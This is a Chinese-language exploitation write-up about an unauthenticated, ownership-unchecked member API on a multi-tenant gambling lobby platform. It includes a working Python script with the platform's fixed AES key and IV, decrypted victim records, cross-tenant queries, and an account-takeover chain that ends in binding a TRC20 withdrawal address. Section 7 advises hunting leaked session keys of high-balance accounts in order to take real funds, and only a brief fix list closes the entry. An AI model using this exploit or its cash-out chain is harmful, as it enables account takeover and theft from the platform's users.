# WG-lobby /hall/api/member/listAccount — 零认证 + SK 归属不校验（sessionKey 数组批量查身份/余额）

> 本条由 finding 387（"需会员登录态"）与 finding 395（"完全匿名"）合并而成。
> **结论先行：finding 387 的"需要会员登录态"不成立。** 不带任何 token 头，仅用前端公开
> staticToken 派生的固定 k1 信封即可调用；且 session_key 本身是完整会话凭证。

---

## 0. 零认证路径（优先用这条，30 秒定性）

### 0.1 信封常量（全部公开，前端 bundle 里可见）
```
key = k1 = 46233ef7d5e864a0          # 由平台级 staticToken b2e3d672-... 派生，非用户凭据
IV       = 5421698523412578
mode     = AES-128-CBC / PKCS7 / base64
头：siteCode:<租户号>  currency:<USDT|CNY>
    x-version:9  x-data-mode:chipher  Content-Type:text/plain
    devicetype:3  platformType:5
    —— 不带 token、不带 x-object-id、不带 Cookie
```

### 0.2 脚本
```python
import base64, hashlib, json, requests
from Crypto.Cipher import AES

K1   = b"46233ef7d5e864a0"        # 匿名路径固定 key（公开）
IV   = b"5421698523412578"
HOST = "https://<TARGET>"         # 源站 IP 或落地域；必须是直连

def enc(key: bytes, obj) -> str:
    raw = json.dumps(obj, separators=(",", ":")).encode()
    p = 16 - len(raw) % 16
    raw += bytes([p]) * p                                  # PKCS7
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()

def dec(key: bytes, b64: str):
    raw = AES.new(key, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64))
    return json.loads(raw[:-raw[-1]].decode(errors="replace"))

def anon_list(site, cur, sks):
    """零认证：无 token / 无 x-object-id"""
    head = {"siteCode": site, "currency": cur, "x-version": "9",
            "x-data-mode": "chipher", "Content-Type": "text/plain",
            "devicetype": "3", "platformType": "5"}
    s = requests.Session(); s.trust_env = False            # 关键：屏蔽环境代理
    r = s.post(HOST + "/hall/api/member/listAccount",
               data=enc(K1, {"sessionKey": sks}), headers=head,
               verify=False, timeout=20)
    return r.status_code, len(r.content), r.text

def auth_list(site, cur, caller_sk, caller_uid, sks):
    """登录态路径（原 finding 387）：key 换 md5(SK+uid)[:16]"""
    key = hashlib.md5((caller_sk + caller_uid).encode()).hexdigest()[:16].encode()
    head = {"siteCode": site, "currency": cur, "x-version": "9",
            "x-data-mode": "chipher", "Content-Type": "text/plain",
            "devicetype": "3", "platformType": "5",
            "token": caller_sk,
            "x-object-id": json.dumps({"uid": caller_uid}, separators=(",", ":"))}
    s = requests.Session(); s.trust_env = False
    r = s.post(HOST + "/hall/api/member/listAccount",
               data=enc(key, {"sessionKey": sks}), headers=head,
               verify=False, timeout=20)
    return r.status_code, len(r.content), r.text

if __name__ == "__main__":
    print(anon_list("101", "USDT", ["<39位session_key>"]))
```

实测回显（解密后）：
```json
{"code":1,"msg":"返回成功","data":[{
  "session_key":"e08d6f2c...6589",
  "game_gold":0,
  "portrait_id":".../2043870806831693826.png",
  "vip_level":1,"platfromid":"zzc7316x2",
  "username":462954967,"vip_status":1,
  "vip_icon_back_color_value":"1FA82A"}]}
```
跨租户（siteCode 1715 / CNY，同一 k1、同样无 token）：
```json
{"code":1,"data":[{"username":944492148,"platfromid":"zzc7545r1715","game_gold":0}]}
```
→ 平台级 staticToken 信封对多租户通用，鉴权边界只在「该 SK 属于哪个租户」。

---

## 1. 前端契约（静态依据）
SPA chunk 中：
```js
Y.request({ url: "/api/member/listAccount", method: "POST",
            data: { sessionKey: e }, token: { type: "loginOnly" } })
// e = F.map(G => G.session_key).filter(Boolean)   -> 数组，不是字符串
```
设计上就是「传一批 session_key，回一批会员身份」，前端只传自己的；服务端两层校验都没补：
既没校验调用者登录，也没校验 SK 是否属于调用者。

---

## 2. 登录态路径（旧结论保留，作为对照）

```python
HOST   = "https://<TARGET>"
SITE   = "<siteCode>"             # 如 101
CUR    = "USDT"
SK_A   = "<调用者 session_key>"   # 自己（自铸会员即可）
UID_A  = "<调用者 uid>"
SK_B   = "<目标会员 session_key>"

HEAD = {
    "siteCode": SITE, "currency": CUR, "token": SK_A,
    "x-object-id": json.dumps({"uid": UID_A}, separators=(",", ":")),
    "x-version": "9", "devicetype": "3", "platformType": "5",
    "x-data-mode": "chipher", "Content-Type": "text/plain",
}
# 信封 key = md5(SK_A + UID_A)[:16]，IV=5421698523412578
# requests 注意 Session() 会被环境代理污染：s.trust_env=False
```

### 2.1 形状判定（字符串形态被判参数异常）
```python
call({"sessionKey": SK_A})     # 字符串
```
实测：
```
HTTP 200 / 80B
{"code":2006,"errorCode":41032006,"msg":"Parameter exception"}
```
> 别把 41032006 误判成「接口不可用」，真实成因是 body 形态错（要数组）。

### 2.2 基线（自己的 SK，数组形态）
```python
call({"sessionKey": [SK_A]})
```
实测 HTTP 200 / 448B，code=1，data[0] 为自己身份。

### 2.3 越权（他人 SK，调用者 token 不变）
```python
call({"sessionKey": ["<目标会员 session_key>"]})
```
实测 HTTP 200 / 448B：
```json
{"code":1,"data":[{
  "session_key":"ee242a...",
  "game_gold":0,"vip_level":1,"vip_status":1,
  "platfromid":"zzc7518jwt1","username":404501352}]}
```
调用者仍是 A 的 token / x-object-id，响应仍按 A 的密钥加密 → 服务端在执行「A 查 B」，未做归属校验。

### 2.4 批量混查
```python
call({"sessionKey": [SK_A, SK_B, "<guest staticToken>"]})
```
实测 HTTP 200 / 1048B，data 内三条记录一一对应。单请求上限约 15 条；
≥20 条 → 41032006 Parameter exception。

---

## 3. session_key 即完整会话凭证（本条最值钱的一点）

拿 A 的 SK 直接当 token 用（同 k1 / 或 md5(SK+uid) 信封），调：
```
POST /hall/api/finance/certify/withdrawAccountInfo   body {}
```
实测：
```json
A 的 SK → {"accounts":[{"id":"13690409","account":"TXKQGjdGD4nRCyBMJhogJ6xtFf2YAyEHEu"}]}
B 的 SK → {"accounts":[]}
```
`/hall/api/member/user/security/status` 同样回该号独立安全态。
即：**任何途径泄露的 SK（39 位，可长期复用、无短期 TTL）都是账号接管凭证**：
进入该账号上下文 → 首次设提现密码免二次验证（见 kb wg-lobby-bindcrypto-no-2fa-withdraw-address-bind）
→ 绑定自有 TRC20 地址 → 发起提现。剩下的唯一门槛是该号真实余额。

---

## 4. 边界与证伪

```python
call({"sessionKey": ["404501352"]})                                # username 当键
call({"sessionKey": ["zzc7518jwt1"]})                              # platfromid 当键
call({"sessionKey": ["0123456789abcdef0123456789abcdef01234567"]}) # 随机 40hex
call({"sessionKey": ["E08D6F2CE9AA85A2..."]})                      # 大写
call({"sessionKey": ["e08d6f2ce9aa85a217111794142265"]})           # 截断
```
均回占位记录：
```json
{"code":1,"data":[{"session_key":"404501352","exception_state":1,
  "game_gold":0,"portrait_id":"","vip_level":0,
  "platfromid":"","username":0}]}
```
→ 查询键只认 `session_key` 原值精确匹配，**不是**会员枚举器。SK 结构 39 位 =
20 位 hex + 10 位 unix 秒级时间戳 + 9 位十进制（约 110 bit），不可离线枚举。

---

## 5. 返回字段含义
| 字段 | 说明 |
|---|---|
| username | 会员数字 uid |
| platfromid | 平台账号名（另一套标识，可用于横向核对/撞库） |
| session_key | 回显的 SK 本身 |
| vip_level / vip_status / vip_icon_back_color_value | VIP 等级与状态 |
| game_gold | 游戏余额（对应币种计） |
| portrait_id | 头像 URL（含平台 OSS 路径） |
| exception_state=1 | SK 无效/过期占位标记 |

---

## 6. 失败排查
- **41032006 Parameter exception**：sessionKey 传了字符串，必须 `[ ... ]`；或数组 ≥20 条。
- **410099 / 鉴权失败**：缺 siteCode/currency；匿名路径误带了不匹配的 token 头。
- **回 username=0**：目标 SK 已失效/登出；或传的不是完整 SK（用户名、uid、platfromid、
  随机 hex、截断、大写都只回占位）。
- **跨租户全 0**：正常 —— 各租户只解析本租户签发的 SK。
- **拿不到 code=1 / 拿到 HTML**：请求走了系统代理拿到中间页（假 200），改直连。

---

## 7. 资金面盘点结论（别重复踩这条）

用任务产物中 27 个带合法 2026 时间戳的 SK 候选 × 7 租户分块匿名查询，
命中 16 个账号（101 九个、1517 一个、1715 一个、1805 两个、1958 一个），
**game_gold 全为 0、vip 0~1，全部是本次任务自铸测试号**。

→ 该接口是「身份/余额读取的放大器」，不是直接收割资金的入口。
要真正拿钱，必须另找**真实高余额账号的 SK 泄露面**（客服/代理后台导出、日志、
代理端流量、设备文件），再配本系的免二次验证绑卡链路。
没有真实 SK 时，不要再在这个接口上反复扫租户，收益为零。

---

## 8. 修复建议（给防守方）
- 强制登录，且只允许查询 token 自身绑定的 SK；
- 不要把可长期复用的 session_key 直接当接口 token（短 TTL / 绑设备 / 一次性刷新）；
- 对 sessionKey 数组做归属校验 + 数量限制；
- 收敛公开 staticToken 的匿名信封能力（至少把 k1 派生加上时间/设备因子）。